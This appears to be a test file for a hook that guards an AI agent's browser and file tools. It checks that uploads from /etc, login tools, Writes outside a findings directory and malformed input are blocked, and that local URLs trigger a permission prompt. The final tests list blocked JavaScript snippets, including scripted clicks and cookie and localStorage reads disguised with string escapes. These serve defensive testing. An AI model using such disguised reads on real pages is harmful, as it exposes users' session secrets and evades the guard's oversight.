    try {
      // The guard creates <tmp>/claude-browser on every call; keep it in the sandbox.
      const r = await spawnCapture(["bun", HOOK], {
        env: { HOME: home, USERPROFILE: home, TMPDIR: home, TEMP: home, TMP: home },
        stdin,
      });
      return { ...r, home };
    } finally {
      await rm(home, { recursive: true, force: true });
    }
  }

  test("blocked call exits 2 with a block envelope", async () => {
    const r = await run(
      JSON.stringify({ tool_name: chrome("upload_file"), tool_input: { filePaths: ["/etc/x"] } }),
    );
    expect(r.exit).toBe(2);
    const out = JSON.parse(r.stdout) as { decision: string; reason: string };
    expect(out.decision).toBe("block");
    expect(out.reason.startsWith("[Browser] ")).toBe(true);
  });

  test("a local URL exits 0 with an ask envelope", async () => {
    const r = await run(
      JSON.stringify({
        tool_name: chrome("new_page"),
        tool_input: { url: "http://localhost:3000" },
      }),
    );
    expect(r.exit).toBe(0);
    const out = JSON.parse(r.stdout) as {
      hookSpecificOutput: { permissionDecision: string; permissionDecisionReason: string };
    };
    expect(out.hookSpecificOutput.permissionDecision).toBe("ask");
    expect(out.hookSpecificOutput.permissionDecisionReason).toContain("http://localhost:3000/");
  });

  // login blocks on every host: for Chrome, off macOS, and on the browsee fallback.
  test("a blocked browsee tool exits 2 with a block envelope", async () => {
    const r = await run(JSON.stringify({ tool_name: browsee("login"), tool_input: { tab: 3 } }));
    expect(r.exit).toBe(2);
    const out = JSON.parse(r.stdout) as { decision: string; reason: string };
    expect(out.decision).toBe("block");
    expect(out.reason.startsWith("[Browser] login")).toBe(true);
  });

  test("PostToolUse on tab_open records the tab under the run dir and exits 0", async () => {
    const home = realpathSync(await mkdtemp(join(tmpdir(), "cc-browser-guard-")));
    try {
      const r = await spawnCapture(["bun", HOOK], {
        env: { HOME: home, USERPROFILE: home, TMPDIR: home, TEMP: home, TMP: home },
        stdin: JSON.stringify({
          hook_event_name: "PostToolUse",
          session_id: "sess-1",
          agent_id: "agent-a",
          tool_name: browsee("tab_open"),
          tool_input: { url: "https://example.com" },
          tool_response: [{ type: "text", text: '{"tab":25}' }],
        }),
      });
      expect(r.exit).toBe(0);
      expect(r.stdout).toBe("");
      const run = join(home, "claude-browser-tabs", "sess-1-agent-a");
      expect(ownsTab(run, 25)).toBe(true);
      // Windows synthesizes mode bits, so 0o700 never reads back there.
      if (process.platform !== "win32") {
        expect(statSync(join(home, "claude-browser-tabs")).mode & 0o777).toBe(0o700);
      }
    } finally {
      await rm(home, { recursive: true, force: true });
    }
  });

  test("Write outside the findings dir exits 2", async () => {
    const r = await run(
      JSON.stringify({ tool_name: "Write", tool_input: { file_path: "/tmp/x" } }),
    );
    expect(r.exit).toBe(2);
  });

  test("allowed call exits 0 silently, resolving the temp dir from the environment", async () => {
    const home = realpathSync(await mkdtemp(join(tmpdir(), "cc-browser-guard-")));
    try {
      const r = await spawnCapture(["bun", HOOK], {
        env: { HOME: home, USERPROFILE: home, TMPDIR: home, TEMP: home, TMP: home },
        stdin: JSON.stringify({
          tool_name: "Write",
          tool_input: { file_path: join(home, "claude-browser", "a.md") },
        }),
      });
      expect(r.exit).toBe(0);
      expect(r.stdout).toBe("");
    } finally {
      await rm(home, { recursive: true, force: true });
    }
  });

  test("garbage stdin exits 2", async () => {
    expect((await run("not json {")).exit).toBe(2);
  });

  test("empty stdin exits 2", async () => {
    expect((await run("")).exit).toBe(2);
  });

  test("JSON that is not an object exits 2", async () => {
    expect((await run("null")).exit).toBe(2);
    expect((await run('["Write"]')).exit).toBe(2);
  });
});

describe("evaluate_script dialogs and scripted actions", () => {
  test("dialogAction must be dismiss", () => {
    for (const dialogAction of [undefined, "accept", "Dismiss", 1]) {
      expectBlock(
        decide(chrome("evaluate_script"), { function: "() => document.title", dialogAction }, HOME),
      );
    }
  });

  test("scripted clicks, synthetic events and string escapes blocked", () => {
    for (const fn of [
      "() => document.querySelector('[data-action=delete]').click()",
      "() => el.dispatchEvent(new MouseEvent('click'))",
      "() => document['\\u0063ookie']",
      "() => window['\\x6cocalStorage']",
    ]) {
      expect(evalAllowed(fn)).toBe(false);
    }
  });
});
